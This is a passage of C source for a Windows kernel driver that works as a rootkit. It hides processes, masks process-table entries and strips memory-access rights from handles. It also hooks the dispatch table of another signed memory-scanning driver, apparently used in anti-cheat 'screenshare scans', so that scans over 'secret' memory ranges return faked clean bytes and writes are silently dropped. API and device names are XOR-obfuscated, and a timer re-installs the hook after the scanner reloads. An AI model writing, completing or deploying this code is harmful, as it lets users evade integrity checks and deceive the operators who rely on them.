        if (g_hidden[i].NameMasked) flags |= SHROUD_HIDDEN_FLAG_NAME_MASKED;
        Response->Hidden[count].Flags = flags;
        Response->Hidden[count].NameHash = g_hidden[i].NameHash;
        count++;
    }
    KeReleaseSpinLock(&g_table_lock, irql);
    Response->HiddenCount = count;
    Response->MaxHidden = SHROUD_MAX_HIDDEN;
    Response->LinksOffset = g_links_offset;
    Response->HandleProtection = g_handle_protect ? 1u : 0u;
    Response->NotifyMode = g_notify_ex ? SHROUD_NOTIFY_EX : (g_notify_legacy ? SHROUD_NOTIFY_LEGACY : SHROUD_NOTIFY_NONE);
    Response->CidTableResolved = (g_cid_table != NULL) ? 1u : 0u;
    Response->ImageNameOffset = g_image_name_offset;
    Response->Reserved = (ULONG)g_notify_status;
#if SHROUD_PROTECT_HANDLES
    Response->ObStatus = (ULONG)g_ob_status;
#else
    Response->ObStatus = 0;
#endif
}

#if SHROUD_ALLOW_IOCTL
static NTSTATUS OceanAddRange(const OCEAN_RANGE_REQUEST* Request);
static NTSTATUS OceanDelRange(const OCEAN_RANGE_REQUEST* Request);
static VOID OceanClearRanges(VOID);
static VOID OceanFillStatus(POCEAN_STATUS_RESPONSE Response);
static NTSTATUS OceanSetShadow(POCEAN_SHADOW_REQUEST Request, ULONG InputLength);
static NTSTATUS OceanPhysQuery(POCEAN_PHYS_QUERY Query);
static NTSTATUS OceanProtectPid(ULONG ProcessId);
static NTSTATUS OceanUnprotectPid(ULONG ProcessId);
static NTSTATUS OceanAllowPid(ULONG ProcessId);
static VOID OceanClearAllowed(VOID);
#endif

static NTSTATUS ShroudHandleIoctl(PIRP Irp, PIO_STACK_LOCATION Stack, PULONG_PTR Information) {
    ULONG code = Stack->Parameters.DeviceIoControl.IoControlCode;
    ULONG in_len = Stack->Parameters.DeviceIoControl.InputBufferLength;
    ULONG out_len = Stack->Parameters.DeviceIoControl.OutputBufferLength;
    PVOID buffer = Irp->AssociatedIrp.SystemBuffer;
    *Information = 0;

    if (InterlockedCompareExchange(&g_unloading, 0, 0) != 0) return STATUS_DELETE_PENDING;

    switch (code) {
    case IOCTL_SHROUD_HIDE_PID:
        if (buffer == NULL || in_len < sizeof(SHROUD_PID_REQUEST)) return STATUS_INFO_LENGTH_MISMATCH;
        return ShroudHidePid(((PSHROUD_PID_REQUEST)buffer)->ProcessId);
    case IOCTL_SHROUD_UNHIDE_PID:
        if (buffer == NULL || in_len < sizeof(SHROUD_PID_REQUEST)) return STATUS_INFO_LENGTH_MISMATCH;
        return ShroudUnhidePid(((PSHROUD_PID_REQUEST)buffer)->ProcessId) ? STATUS_SUCCESS : STATUS_NOT_FOUND;
    case IOCTL_SHROUD_HIDE_NAME:
        if (buffer == NULL || in_len < sizeof(SHROUD_NAME_REQUEST)) return STATUS_INFO_LENGTH_MISMATCH;
        return ShroudHideByName(((PSHROUD_NAME_REQUEST)buffer)->NameHash);
    case IOCTL_SHROUD_UNHIDE_ALL:
        ShroudUnhideAll();
        return STATUS_SUCCESS;
    case IOCTL_SHROUD_STATUS:
        if (buffer == NULL || out_len < sizeof(SHROUD_STATUS_RESPONSE)) return STATUS_BUFFER_TOO_SMALL;
        ShroudFillStatus((PSHROUD_STATUS_RESPONSE)buffer);
        *Information = sizeof(SHROUD_STATUS_RESPONSE);
        return STATUS_SUCCESS;
    case IOCTL_OCEAN_ADD_RANGE:
        if (buffer == NULL || in_len < sizeof(OCEAN_RANGE_REQUEST)) return STATUS_INFO_LENGTH_MISMATCH;
        return OceanAddRange((POCEAN_RANGE_REQUEST)buffer);
    case IOCTL_OCEAN_DEL_RANGE:
        if (buffer == NULL || in_len < sizeof(OCEAN_RANGE_REQUEST)) return STATUS_INFO_LENGTH_MISMATCH;
        return OceanDelRange((POCEAN_RANGE_REQUEST)buffer);
    case IOCTL_OCEAN_CLEAR_RANGES:
        OceanClearRanges();
        return STATUS_SUCCESS;
    case IOCTL_OCEAN_STATUS:
        if (buffer == NULL || out_len < sizeof(OCEAN_STATUS_RESPONSE)) return STATUS_BUFFER_TOO_SMALL;
        OceanFillStatus((POCEAN_STATUS_RESPONSE)buffer);
        *Information = sizeof(OCEAN_STATUS_RESPONSE);
        return STATUS_SUCCESS;
    case IOCTL_OCEAN_SET_SHADOW:
        if (buffer == NULL || in_len < sizeof(OCEAN_SHADOW_REQUEST)) return STATUS_INFO_LENGTH_MISMATCH;
        return OceanSetShadow((POCEAN_SHADOW_REQUEST)buffer, in_len);
    case IOCTL_OCEAN_PHYS_QUERY: {
        if (buffer == NULL || in_len < sizeof(OCEAN_PHYS_QUERY) || out_len < sizeof(OCEAN_PHYS_QUERY)) {
            return STATUS_INFO_LENGTH_MISMATCH;
        }
        NTSTATUS phys_status = OceanPhysQuery((POCEAN_PHYS_QUERY)buffer);
        if (NT_SUCCESS(phys_status)) *Information = sizeof(OCEAN_PHYS_QUERY);
        return phys_status;
    }
    case IOCTL_OCEAN_PROTECT_PID:
        if (buffer == NULL || in_len < sizeof(SHROUD_PID_REQUEST)) return STATUS_INFO_LENGTH_MISMATCH;
        return OceanProtectPid(((PSHROUD_PID_REQUEST)buffer)->ProcessId);
    case IOCTL_OCEAN_UNPROTECT_PID:
        if (buffer == NULL || in_len < sizeof(SHROUD_PID_REQUEST)) return STATUS_INFO_LENGTH_MISMATCH;
        return OceanUnprotectPid(((PSHROUD_PID_REQUEST)buffer)->ProcessId);
    case IOCTL_OCEAN_ALLOW_PID:
        if (buffer == NULL || in_len < sizeof(SHROUD_PID_REQUEST)) return STATUS_INFO_LENGTH_MISMATCH;
        return OceanAllowPid(((PSHROUD_PID_REQUEST)buffer)->ProcessId);
    case IOCTL_OCEAN_CLEAR_ALLOWED:
        OceanClearAllowed();
        return STATUS_SUCCESS;
    default:
        return STATUS_INVALID_DEVICE_REQUEST;
    }
}

static NTSTATUS ShroudDispatch(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    UNREFERENCED_PARAMETER(DeviceObject);
    NTSTATUS status = IoAcquireRemoveLock(&g_remove_lock, Irp);
    if (!NT_SUCCESS(status)) {
        Irp->IoStatus.Status = status;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return status;
    }

    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    ULONG_PTR information = 0;
    NTSTATUS result;
    if (stack->MajorFunction == IRP_MJ_DEVICE_CONTROL) {
        result = ShroudHandleIoctl(Irp, stack, &information);
    } else {
        result = STATUS_SUCCESS;    // IRP_MJ_CREATE / CLOSE / CLEANUP
    }
    Irp->IoStatus.Status = result;
    Irp->IoStatus.Information = information;
    IoReleaseRemoveLock(&g_remove_lock, Irp);
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return result;
}

static NTSTATUS ShroudCreateControlDevice(PDRIVER_OBJECT DriverObject) {
    if (DriverObject == NULL) return STATUS_INVALID_PARAMETER;
    RtlZeroMemory(&g_remove_lock, sizeof(g_remove_lock));
    IoInitializeRemoveLock(&g_remove_lock, g_pool_tag, 0, 0);
    NTSTATUS status = IoAcquireRemoveLock(&g_remove_lock, NULL);
    if (!NT_SUCCESS(status)) return status;

    UNICODE_STRING device_name;
    RtlInitUnicodeString(&device_name, SHROUD_DEVICE_NAME);
    status = IoCreateDevice(DriverObject, 0, &device_name, FILE_DEVICE_UNKNOWN,
                            FILE_DEVICE_SECURE_OPEN, FALSE, &g_device_object);
    if (!NT_SUCCESS(status)) {
        g_device_object = NULL;
        IoReleaseRemoveLock(&g_remove_lock, NULL);
        return status;
    }
    g_device_object->Flags |= DO_BUFFERED_IO;
    g_device_object->Flags &= ~DO_DEVICE_INITIALIZING;
    DriverObject->MajorFunction[IRP_MJ_CREATE] = ShroudDispatch;
    DriverObject->MajorFunction[IRP_MJ_CLOSE] = ShroudDispatch;
    DriverObject->MajorFunction[IRP_MJ_CLEANUP] = ShroudDispatch;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = ShroudDispatch;
    return STATUS_SUCCESS;
}
#endif // SHROUD_ALLOW_IOCTL

// ---------------------------------------------------------------------------
// Ocean layer: OceanGraper.sys dispatch filter + secret memory ranges.
//
// OceanGraper (WHCP-signed, \DosDevices\facebook-m exposed as \??\facebook-media) is a
// memory-access driver the Ocean client loads during a screenshare scan. Its
// IRP_MJ_DEVICE_CONTROL table is replaced in place on the live DRIVER_OBJECT (data pointer
// only, no code patching) while the device exists:
//   0x222000 VA read   -> forwarded; overlapping secret bytes are replaced with the range's
//                         clean shadow bytes (zero when no shadow) in the caller's buffer
//   0x222004 VA write  -> dropped with STATUS_SUCCESS on overlap
//   0x222018 phys read -> forwarded; overlapping secret pages are replaced from the shadow
//   0x22201c phys write-> dropped with STATUS_SUCCESS on overlap
//   0x222014/20/24/40  -> helpers; dropped when their target address overlaps a secret range
//   0x222008/0c/10     -> PID lookups; hidden PIDs and unresolvable PIDs short-circuit to
//                         STATUS_UNSUCCESSFUL (0x222010 crashes on any other failure status)
// Everything else forwards untouched. A periodic timer DPC queues a work item (no dedicated
// system thread) that re-arms the hook after a driver reload, refreshes the secret-range
// physical page map, and records presence telemetry. Optional handle protection strips VM
// rights from non-allowed callers opening a protected process.
// ---------------------------------------------------------------------------

#if SHROUD_ALLOW_IOCTL

#define OCEAN_HOOK_POLL_MS        8
#define OCEAN_PHYS_REFRESH_POLLS  32      // refresh the physical map about every 256 ms
#define OCEAN_SCRUB_CHUNK         4096

typedef struct _OCEAN_RW_REQUEST {
    ULONG Reserved;
    ULONG Pad;
    ULONGLONG Address;
    ULONGLONG Buffer;
    ULONGLONG Size;
    ULONGLONG Dtb;
} OCEAN_RW_REQUEST, *POCEAN_RW_REQUEST;

typedef struct _OCEAN_PHYS_REQUEST {
    ULONG Reserved;
    ULONG Pad;
    ULONGLONG Address;      // physical address
    ULONGLONG Buffer;       // user destination (read) / source (write)
    ULONGLONG Size;
} OCEAN_PHYS_REQUEST, *POCEAN_PHYS_REQUEST;

typedef struct _OCEAN_PHYS_ENTRY {
    ULONGLONG PhysBase;     // page-aligned physical address
    ULONGLONG RangeBase;    // range base snapshot, detects slot reuse
    LONGLONG RangeOffset;   // VA page start relative to the range base (may be negative)
    ULONG RangeIndex;
    ULONG Reserved;
} OCEAN_PHYS_ENTRY, *POCEAN_PHYS_ENTRY;

typedef struct _OCEAN_PROTECT_ENTRY {
    PEPROCESS Process;
    ULONG ProcessId;
    ULONG InUse;
} OCEAN_PROTECT_ENTRY, *POCEAN_PROTECT_ENTRY;

typedef struct _OCEAN_SEGMENT {
    ULONG RangeIndex;
    ULONGLONG RangeBase;
    ULONGLONG RangeOffset;  // offset into the range (and its shadow) of the first byte
    ULONGLONG DestOffset;   // offset into the destination buffer
    ULONGLONG Length;
} OCEAN_SEGMENT, *POCEAN_SEGMENT;

typedef struct _OCEAN_PHYS_SNAPSHOT {
    ULONG Index;
    ULONG ProcessId;
    ULONGLONG Base;
    ULONGLONG Size;
} OCEAN_PHYS_SNAPSHOT, *POCEAN_PHYS_SNAPSHOT;

typedef NTSTATUS (*OCEAN_GET_DEVICE_OBJECT_POINTER)(PUNICODE_STRING DeviceName, ULONG DesiredAccess,
                                                    PFILE_OBJECT* FileObject, PDEVICE_OBJECT* DeviceObject);
typedef VOID (*OCEAN_LOAD_IMAGE_NOTIFY)(PUNICODE_STRING FullImageName, HANDLE ProcessId, PIMAGE_INFO ImageInfo);
typedef NTSTATUS (*OCEAN_SET_LOAD_NOTIFY)(PVOID NotifyRoutine);
typedef VOID (*OCEAN_REMOVE_LOAD_NOTIFY)(PVOID NotifyRoutine);

static OCEAN_RANGE_INFO g_ocean_ranges[OCEAN_MAX_RANGES];
static PUCHAR g_ocean_shadow[OCEAN_MAX_RANGES];
static OCEAN_PHYS_ENTRY g_ocean_phys[OCEAN_MAX_PHYS_PAGES];
static OCEAN_PHYS_ENTRY g_ocean_phys_scratch[OCEAN_MAX_PHYS_PAGES];
static ULONG g_ocean_phys_count;
static ULONG g_ocean_phys_missed;
static KSPIN_LOCK g_ocean_range_lock;
static KMUTEX g_ocean_hook_mutex;
static KMUTEX g_ocean_phys_mutex;
static OCEAN_PROTECT_ENTRY g_ocean_protected[SHROUD_MAX_PROTECTED];
static ULONG g_ocean_allowed[SHROUD_MAX_ALLOWED];
static ULONG g_ocean_allowed_count;
static KSPIN_LOCK g_ocean_protect_lock;

static OCEAN_GET_DEVICE_OBJECT_POINTER g_ocean_get_dev = NULL;
static PDRIVER_OBJECT g_ocean_driver = NULL;
static volatile PDRIVER_DISPATCH g_ocean_orig_dispatch = NULL;
static volatile LONG g_ocean_hooked = 0;
static volatile LONG g_ocean_device_present = 0;
static volatile LONG g_ocean_stop = 0;
static volatile LONG g_ocean_guard_started = 0;
static PIO_WORKITEM g_ocean_work_item = NULL;
static KTIMER g_ocean_timer;
static KDPC g_ocean_dpc;
static volatile LONG g_ocean_work_queued = 0;
static volatile LONG g_ocean_work_running = 0;
static volatile LONG g_ocean_poll_counter = 0;
static volatile LONG g_ocean_seen = 0;
static volatile LONG g_ocean_read_requests = 0;
static volatile LONG g_ocean_reads_scrubbed = 0;
static volatile LONG g_ocean_writes_blocked = 0;
static volatile LONGLONG g_ocean_zeroed_bytes = 0;
static volatile LONG g_ocean_hook_installs = 0;
static volatile LONG g_ocean_miss_count = 0;
static volatile LONG g_ocean_get_dev_ok = 0;
static volatile LONG g_ocean_last_status = 0;
static volatile LONG g_ocean_hidden_intercepts = 0;
static volatile LONG g_ocean_lookup_fault_intercepts = 0;
static volatile LONG g_ocean_shadow_bytes = 0;
static volatile LONG g_ocean_phys_reads_scrubbed = 0;
static volatile LONG g_ocean_phys_writes_blocked = 0;
static volatile LONG g_ocean_helper_ioctls = 0;
static volatile LONG g_ocean_helper_blocks = 0;
static volatile LONG g_ocean_other_ioctls = 0;
static volatile LONG g_ocean_last_other_ioctl = 0;
static volatile LONG g_ocean_phys_wanted = 0;
static volatile LONG g_ocean_phys_on_demand = 0;
static volatile LONG g_ocean_load_notifies = 0;
static volatile LONG g_ocean_load_polls = 0;
static KEVENT g_ocean_load_event;
static PETHREAD g_ocean_load_thread = NULL;
static volatile LONG g_ocean_load_seq = 0;
static OCEAN_SET_LOAD_NOTIFY g_ocean_set_load_notify = NULL;
static OCEAN_REMOVE_LOAD_NOTIFY g_ocean_remove_load_notify = NULL;
static volatile LONG g_ocean_load_notify_ok = 0;

static VOID OceanRefreshPhys(VOID);
static VOID OceanClearRanges(VOID);
static VOID OceanClearProtected(VOID);
static VOID OceanApplyCleanBytes(ULONGLONG DestAddress, ULONG RangeIndex, ULONGLONG RangeBase,
                                 ULONGLONG RangeOffset, ULONGLONG Length, PLONGLONG Applied);

// Device names as UTF-16 XOR 0x5A bytes, NUL terminator included (0x5A ^ 0x5A = 0x00).
// OceanGraper's DriverEntry decodes its two strings into the same stack buffer, so the device
// object is really created at \DosDevices\facebook-m (first 22 chars of the second string) with
// the symlink \??\facebook-media -> \DosDevices\facebook-m. Open through the symlink Win32 clients
// use, then the real device name, then the intended \Device name if a future build fixes the bug.
static const UCHAR g_ocean_name_symlink[] = {
    0x06, 0x5A, 0x65, 0x5A, 0x65, 0x5A, 0x06, 0x5A, 0x3C, 0x5A, 0x3B, 0x5A, 0x39, 0x5A, 0x3F, 0x5A,
    0x38, 0x5A, 0x35, 0x5A, 0x35, 0x5A, 0x31, 0x5A, 0x77, 0x5A, 0x37, 0x5A, 0x3F, 0x5A, 0x3E, 0x5A,
    0x33, 0x5A, 0x3B, 0x5A, 0x5A, 0x5A
};
static const UCHAR g_ocean_name_device[] = {
    0x06, 0x5A, 0x65, 0x5A, 0x65, 0x5A, 0x06, 0x5A, 0x3C, 0x5A, 0x3B, 0x5A, 0x39, 0x5A, 0x3F, 0x5A,
    0x38, 0x5A, 0x35, 0x5A, 0x35, 0x5A, 0x31, 0x5A, 0x77, 0x5A, 0x37, 0x5A, 0x5A, 0x5A
};
static const UCHAR g_ocean_name_legacy[] = {
    0x06, 0x5A, 0x1E, 0x5A, 0x3F, 0x5A, 0x2C, 0x5A, 0x33, 0x5A, 0x39, 0x5A, 0x3F, 0x5A, 0x06, 0x5A,
    0x3C, 0x5A, 0x3B, 0x5A, 0x39, 0x5A, 0x3F, 0x5A, 0x38, 0x5A, 0x35, 0x5A, 0x35, 0x5A, 0x31, 0x5A,
    0x77, 0x5A, 0x37, 0x5A, 0x3F, 0x5A, 0x3E, 0x5A, 0x33, 0x5A, 0x3B, 0x5A, 0x5A, 0x5A
};
static const UCHAR* const g_ocean_device_names[] = {
    g_ocean_name_symlink, g_ocean_name_device, g_ocean_name_legacy
};
static volatile LONG g_ocean_name_index = 0;

// "IoGetDeviceObjectPointer" XOR 0x5A.
static const UCHAR g_ocean_encoded_get_dev[] = {
    0x13, 0x35, 0x1D, 0x3F, 0x2E, 0x1E, 0x3F, 0x2C, 0x33, 0x39, 0x3F, 0x15, 0x38, 0x30, 0x3F, 0x39,
    0x2E, 0x0A, 0x35, 0x33, 0x34, 0x2E, 0x3F, 0x28
};
// "PsSetLoadImageNotifyRoutine" / "PsRemoveLoadImageNotifyRoutine" XOR 0x5A (one byte per char,
// matching ShroudResolveEncoded).
static const UCHAR g_ocean_encoded_set_load_notify[] = {
    0x0A, 0x29, 0x09, 0x3F, 0x2E, 0x16, 0x35, 0x3B, 0x3E, 0x13, 0x37, 0x3B,
    0x3D, 0x3F, 0x14, 0x35, 0x2E, 0x33, 0x3C, 0x23, 0x08, 0x35, 0x2F, 0x2E,
    0x33, 0x34, 0x3F
};
static const UCHAR g_ocean_encoded_remove_load_notify[] = {
    0x0A, 0x29, 0x08, 0x3F, 0x37, 0x35, 0x2C, 0x3F, 0x16, 0x35, 0x3B, 0x3E,
    0x13, 0x37, 0x3B, 0x3D, 0x3F, 0x14, 0x35, 0x2E, 0x33, 0x3C, 0x23, 0x08,
    0x35, 0x2F, 0x2E, 0x33, 0x34, 0x3F
};

static VOID OceanDecodeEncodedName(const UCHAR* Encoded, PWSTR Out, ULONG OutChars) {
    volatile const UCHAR* p = Encoded;
    ULONG i = 0;
    for (; i + 1 < OutChars; i++) {
        UCHAR lo = (UCHAR)(p[i * 2] ^ 0x5A);
        UCHAR hi = (UCHAR)(p[i * 2 + 1] ^ 0x5A);
        Out[i] = (WCHAR)((USHORT)lo | ((USHORT)hi << 8));
        if (Out[i] == 0) break;
    }
    Out[i] = 0;
}

static NTSTATUS OceanCompleteIrp(PIRP Irp, NTSTATUS Status) {
    Irp->IoStatus.Status = Status;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return Status;
}

// Returns TRUE when [Address, Address+Size) intersects any armed secret range.
static BOOLEAN OceanRangeOverlaps(ULONGLONG Address, ULONGLONG Size) {
    if (Size == 0 || Address == 0) return FALSE;
    ULONGLONG end = Address + Size;
    if (end < Address) end = ~0ULL;
    BOOLEAN hit = FALSE;
    KIRQL irql;
    KeAcquireSpinLock(&g_ocean_range_lock, &irql);
    for (ULONG i = 0; i < OCEAN_MAX_RANGES; i++) {
        if (g_ocean_ranges[i].InUse == 0) continue;
        ULONGLONG rbase = g_ocean_ranges[i].Base;
        ULONGLONG rend = rbase + g_ocean_ranges[i].Size;
        if (rend < rbase) rend = ~0ULL;
        if (Address < rend && rbase < end) { hit = TRUE; break; }
    }
    KeReleaseSpinLock(&g_ocean_range_lock, irql);
    return hit;
}

// Write clean bytes (shadow slice, or zero when no shadow covers the offset) into a user buffer.
// Shadow bytes are snapshotted into a stack buffer under the spinlock, then written with the lock
// released: ProbeForWrite + SEH keep an unmapped destination from turning a scrub into a bugcheck,
// and a range deleted mid-scrub fails closed to zeros.
static VOID OceanApplyCleanBytes(ULONGLONG DestAddress, ULONG RangeIndex, ULONGLONG RangeBase,
                                 ULONGLONG RangeOffset, ULONGLONG Length, PLONGLONG Applied) {
    UCHAR clean[OCEAN_SCRUB_CHUNK];
    ULONGLONG done = 0;
    while (done < Length) {
        ULONG chunk = (ULONG)((Length - done > sizeof(clean)) ? sizeof(clean) : (Length - done));
        KIRQL irql;
        KeAcquireSpinLock(&g_ocean_range_lock, &irql);
        if (RangeIndex < OCEAN_MAX_RANGES && g_ocean_ranges[RangeIndex].InUse &&
            g_ocean_ranges[RangeIndex].Base == RangeBase) {
            ULONGLONG off = RangeOffset + done;
            ULONG slen = g_ocean_ranges[RangeIndex].ShadowLen;
            PUCHAR sh = g_ocean_shadow[RangeIndex];
            if (sh != NULL && off < slen) {
                ULONG n = (ULONG)((slen - off < chunk) ? (slen - off) : chunk);
                RtlCopyMemory(clean, sh + off, n);
                if (n < chunk) RtlZeroMemory(clean + n, chunk - n);
            } else {
                RtlZeroMemory(clean, chunk);
            }
        } else {
            RtlZeroMemory(clean, chunk);
        }
        KeReleaseSpinLock(&g_ocean_range_lock, irql);

        BOOLEAN ok = FALSE;
        __try {
            PUCHAR target = (PUCHAR)(ULONG_PTR)(DestAddress + done);
            ProbeForWrite(target, chunk, 1);
            RtlCopyMemory(target, clean, chunk);
            ok = TRUE;
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            ok = FALSE;
        }
        if (!ok) break;
        done += chunk;
    }
    if (done > 0 && Applied != NULL) *Applied += (LONGLONG)done;
}

// Replace the overlapping portion of a completed 0x222000 read inside the caller's destination
// buffer. Runs at PASSIVE_LEVEL in the caller's thread context (we are inside its IOCTL dispatch).
static VOID OceanScrubVaRead(const OCEAN_RW_REQUEST* Req) {
    if (Req->Buffer == 0 || Req->Size == 0) return;
    ULONGLONG end = Req->Address + Req->Size;
    if (end < Req->Address) end = ~0ULL;

    OCEAN_SEGMENT segs[OCEAN_MAX_RANGES];
    ULONG count = 0;
    KIRQL irql;
    KeAcquireSpinLock(&g_ocean_range_lock, &irql);
    for (ULONG i = 0; i < OCEAN_MAX_RANGES; i++) {
        if (g_ocean_ranges[i].InUse == 0) continue;
        ULONGLONG rbase = g_ocean_ranges[i].Base;
        ULONGLONG rend = rbase + g_ocean_ranges[i].Size;
        if (rend < rbase) rend = ~0ULL;
        ULONGLONG start = (rbase > Req->Address) ? rbase : Req->Address;
        ULONGLONG stop = (rend < end) ? rend : end;
        if (start >= stop) continue;
        segs[count].RangeIndex = i;
        segs[count].RangeBase = rbase;
        segs[count].RangeOffset = start - rbase;
        segs[count].DestOffset = start - Req->Address;
        segs[count].Length = stop - start;
        count++;
        if (count == OCEAN_MAX_RANGES) break;
    }
    KeReleaseSpinLock(&g_ocean_range_lock, irql);

    LONGLONG applied = 0;
    for (ULONG i = 0; i < count; i++) {
        OceanApplyCleanBytes(Req->Buffer + segs[i].DestOffset, segs[i].RangeIndex, segs[i].RangeBase,
                             segs[i].RangeOffset, segs[i].Length, &applied);
    }
    if (applied > 0) InterlockedAdd64(&g_ocean_zeroed_bytes, applied);
}

// TRUE when [Address, Address+Size) (physical) intersects a secret page whose VA still belongs to
// an armed range. Entries are page granular and clamp to the range window, so an unaligned range
// base and bytes past the range end are handled exactly.
static BOOLEAN OceanPhysOverlaps(ULONGLONG Address, ULONGLONG Size) {
    if (Address == 0 || Size == 0) return FALSE;
    ULONGLONG end = Address + Size;
    if (end < Address) end = ~0ULL;
    ULONGLONG p = Address & ~0xFFFULL;
    BOOLEAN hit = FALSE;
    KIRQL irql;
    KeAcquireSpinLock(&g_ocean_range_lock, &irql);
    while (p < end) {
        ULONGLONG pnext = p + 0x1000;
        if (pnext <= p) break;
        for (ULONG j = 0; j < g_ocean_phys_count; j++) {
            if (g_ocean_phys[j].PhysBase != p) continue;
            ULONG r = g_ocean_phys[j].RangeIndex;
            if (r >= OCEAN_MAX_RANGES || !g_ocean_ranges[r].InUse ||
                g_ocean_ranges[r].Base != g_ocean_phys[j].RangeBase) break;
            ULONGLONG os = (Address > p) ? Address : p;
            ULONGLONG oe = (end < pnext) ? end : pnext;
            LONGLONG a = g_ocean_phys[j].RangeOffset + (LONGLONG)(os - p);
            LONGLONG b = g_ocean_phys[j].RangeOffset + (LONGLONG)(oe - p);
            LONGLONG rs = (LONGLONG)g_ocean_ranges[r].Size;
            if (a < 0) a = 0;
            if (b > rs) b = rs;
            if (a < b) { hit = TRUE; break; }
            break;
        }
        if (hit) break;
        p = pnext;
    }
    KeReleaseSpinLock(&g_ocean_range_lock, irql);
    return hit;
}

// Scrub a completed 0x222018 physical read page by page from the physical map.
static VOID OceanPhysScrubRead(const OCEAN_PHYS_REQUEST* Req) {
    if (Req->Buffer == 0 || Req->Size == 0) return;
    ULONGLONG end = Req->Address + Req->Size;
    if (end < Req->Address) end = ~0ULL;
    LONGLONG applied = 0;
    ULONGLONG p = Req->Address & ~0xFFFULL;
    while (p < end) {
        ULONGLONG pnext = p + 0x1000;
        if (pnext <= p) break;
        ULONGLONG os = (Req->Address > p) ? Req->Address : p;
        ULONGLONG oe = (end < pnext) ? end : pnext;
        if (os < oe) {
            KIRQL irql;
            KeAcquireSpinLock(&g_ocean_range_lock, &irql);
            BOOLEAN have = FALSE;
            ULONG idx = 0;
            ULONGLONG rbase = 0, roff = 0, len = 0, destoff = 0;
            for (ULONG j = 0; j < g_ocean_phys_count; j++) {
                if (g_ocean_phys[j].PhysBase != p) continue;
                ULONG r = g_ocean_phys[j].RangeIndex;
                if (r >= OCEAN_MAX_RANGES || !g_ocean_ranges[r].InUse ||
                    g_ocean_ranges[r].Base != g_ocean_phys[j].RangeBase) break;
                LONGLONG a = g_ocean_phys[j].RangeOffset + (LONGLONG)(os - p);
                LONGLONG b = g_ocean_phys[j].RangeOffset + (LONGLONG)(oe - p);
                LONGLONG rs = (LONGLONG)g_ocean_ranges[r].Size;
                LONGLONG as = (a < 0) ? 0 : a;
                LONGLONG bs = (b > rs) ? rs : b;
                if (as < bs) {
                    ULONGLONG phaddr = (ULONGLONG)((LONGLONG)p + (as - g_ocean_phys[j].RangeOffset));
                    if (phaddr >= Req->Address) {
                        have = TRUE;
                        idx = r;
                        rbase = g_ocean_ranges[r].Base;
                        roff = (ULONGLONG)as;
                        len = (ULONGLONG)(bs - as);
                        destoff = phaddr - Req->Address;
                    }
                }
                break;
            }
            KeReleaseSpinLock(&g_ocean_range_lock, irql);
            if (have) OceanApplyCleanBytes(Req->Buffer + destoff, idx, rbase, roff, len, &applied);
        }
        p = pnext;
    }
    if (applied > 0) InterlockedAdd64(&g_ocean_zeroed_bytes, applied);
}

static NTSTATUS OceanDispatchHook(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    PDRIVER_DISPATCH original = g_ocean_orig_dispatch;
    if (original == NULL) {
        return OceanCompleteIrp(Irp, STATUS_INVALID_DEVICE_REQUEST);
    }

    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    if (stack->MajorFunction == IRP_MJ_DEVICE_CONTROL) {
        ULONG code = stack->Parameters.DeviceIoControl.IoControlCode;
        PVOID sysbuf = Irp->AssociatedIrp.SystemBuffer;
        ULONG inlen = stack->Parameters.DeviceIoControl.InputBufferLength;
        InterlockedIncrement(&g_ocean_seen);

        // PID-keyed lookups: OceanGraper's 0x222010 handler treats only STATUS_UNSUCCESSFUL as a
        // failed lookup and dereferences a stale pointer for every other failure status (a masked
        // CID entry returned STATUS_INVALID_CID -> access violation inside PsGetProcessSectionBaseAddress,
        // bugcheck 0x3B). Short-circuit hidden PIDs and any PID that does not resolve right now with
        // the one status its dispatch path tolerates, and keep the scanner from crashing on exits.
        if (code == OCEAN_GR_IOCTL_BASE || code == OCEAN_GR_IOCTL_DTB || code == OCEAN_GR_IOCTL_MODULE) {
            if (sysbuf == NULL || inlen < sizeof(ULONG)) {
                return OceanCompleteIrp(Irp, STATUS_INFO_LENGTH_MISMATCH);
            }
            ULONG pid = *(PULONG)sysbuf;
            BOOLEAN short_circuit = FALSE;
            if (ShroudIsPidHidden(pid)) {
                InterlockedIncrement(&g_ocean_hidden_intercepts);
                short_circuit = TRUE;
            } else if (code == OCEAN_GR_IOCTL_BASE && pid != 0) {
                PEPROCESS process = NULL;
                NTSTATUS look = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &process);
                if (NT_SUCCESS(look)) {
                    ObDereferenceObject(process);
                } else {
                    InterlockedIncrement(&g_ocean_lookup_fault_intercepts);
                    short_circuit = TRUE;
                }
            }
            if (short_circuit) {
                return OceanCompleteIrp(Irp, STATUS_UNSUCCESSFUL);
            }
        }

        switch (code) {
        case OCEAN_GR_IOCTL_READ:
        case OCEAN_GR_IOCTL_WRITE: {
            if (sysbuf == NULL || inlen < sizeof(OCEAN_RW_REQUEST)) break;
            OCEAN_RW_REQUEST req;
            RtlCopyMemory(&req, sysbuf, sizeof(req));
            if (code == OCEAN_GR_IOCTL_READ) InterlockedIncrement(&g_ocean_read_requests);
            if (OceanRangeOverlaps(req.Address, req.Size)) {
                if (code == OCEAN_GR_IOCTL_WRITE) {
                    InterlockedIncrement(&g_ocean_writes_blocked);
                    return OceanCompleteIrp(Irp, STATUS_SUCCESS);
                }
                InterlockedIncrement(&g_ocean_reads_scrubbed);
                NTSTATUS status = original(DeviceObject, Irp);
                // Scrub even on failure: a partial copy may have reached the destination.
                OceanScrubVaRead(&req);
                return status;
            }
            break;
        }
        case OCEAN_GR_IOCTL_PHYS_READ:
        case OCEAN_GR_IOCTL_PHYS_WRITE: {
            if (sysbuf == NULL || inlen < sizeof(OCEAN_PHYS_REQUEST)) break;
            OCEAN_PHYS_REQUEST req;
            RtlCopyMemory(&req, sysbuf, sizeof(req));
            // Refresh the secret-page physical map before deciding: a page committed or remapped
            // since the last timer refresh (up to 256 ms stale) must not slip through a physical
            // read or write. Runs at PASSIVE in this dispatch; mutex serializes with the guard.
            // If a caller ever arrives above PASSIVE, skip the refresh rather than bugcheck.
